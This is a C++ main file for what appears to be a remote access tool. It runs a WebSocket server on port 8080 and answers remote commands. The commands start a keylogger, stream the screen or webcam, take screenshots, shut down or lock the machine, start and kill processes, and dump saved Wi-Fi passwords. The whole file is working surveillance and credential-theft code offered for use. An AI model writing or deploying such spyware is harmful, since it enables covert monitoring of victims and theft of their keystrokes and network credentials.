#include "keylogger.hpp"
#include "power.hpp"
#include "process.hpp"
#include "stream.hpp"
#include "wifi_scanner.hpp"

#include <boost/beast.hpp>
#include <boost/asio.hpp>
#include <boost/beast/websocket.hpp>
#include <iostream>

int main() {
    boost::asio::io_context io;
    boost::asio::ip::tcp::acceptor acceptor(io, 
        boost::asio::ip::tcp::endpoint(boost::asio::ip::tcp::v4(), 8080));

    boost::asio::ip::tcp::socket socket(io);
    
    acceptor.accept(socket);
    
    std::cout << "Client connected!" << std::endl;
    
    auto ws = std::make_shared<boost::beast::websocket::stream<boost::asio::ip::tcp::socket>>(std::move(socket));
    ws->accept();
    std::cout << "WebSocket handshake completed." << std::endl;
    
    std::shared_ptr<Stream> stream_ptr = nullptr;
    std::shared_ptr<KeyLogger> keylogger_ptr = nullptr;
    while (true) {
        boost::beast::flat_buffer buffer;
        boost::system::error_code ec;

        ws->read(buffer, ec);

        if (ec == boost::beast::websocket::error::closed) break;
        
        std::string response = boost::beast::buffers_to_string(buffer.data());
        
        if (response == "screenshot") {
            stream_ptr = std::make_shared<Stream>(ws);
            std::thread([stream_ptr]() {
                stream_ptr->screenshot();
            }).detach();
        }
        if (response == "screen start") {
            stream_ptr = std::make_shared<Stream>(ws);
            std::thread([stream_ptr]() {
                stream_ptr->stream_start(true);
            }).detach();
        }
        else if (response == "webcam start") {
            stream_ptr = std::make_shared<Stream>(ws);
            std::thread([stream_ptr]() {
                stream_ptr->stream_start(false);
            }).detach();
        }
        else if (response == "screen stop" || response == "webcam stop") {
            if (stream_ptr) {
                stream_ptr->stream_stop();
                stream_ptr = nullptr;
            }
        }
        else if (response == "keylog start") {
            keylogger_ptr = std::make_shared<KeyLogger>(ws);
            std::thread([keylogger_ptr]() {
                keylogger_ptr->run();
            }).detach();
        }
        else if (response == "keylog stop") {
            if (keylogger_ptr) {
                keylogger_ptr->stop();
                keylogger_ptr = nullptr;
            }
        }
        else if (response == "shutdown") {
            Power power(ws);
            power.shutdown();
        }
        else if (response == "restart") {
            Power power(ws);
            power.restart();
        }
        else if (response == "lock") {
            Power power(ws);
            power.lock_screen();
        }
        else if (response == "list process") {
            Process process(ws);
            process.list_processes();
        }
        else if (response == "list app") {
            Process process(ws);
            process.list_applications();
        }
        else if (response.rfind("start ", 0) == 0) {
            std::string name = response.substr(6);
            Process process(ws);
            process.start(name);
        }
        else if (response.rfind("stop ", 0) == 0) {
            std::string name = response.substr(5);
            Process process(ws);
            process.stop(name);
        }
        else if (response == "list all wifi") {
            std::vector<std::string> profiles = get_wifi_profiles();
            std::string output;
            for (const auto& profile : profiles) {
                output += profile + ": "+ get_wifi_password(profile) + "\n";
                ws->binary(false);
                ws->write(boost::asio::buffer(output));
            }
        }
        else if (response.rfind("get wifi ", 0) == 0) {
            std::string profile = response.substr(9);
            std::string output = profile + ": " + get_wifi_password(profile) + "\n";
            
            ws->binary(false);
            ws->write(boost::asio::buffer(output));
        }
        if (response.size()) std::cout << response << '\n';
    }
}

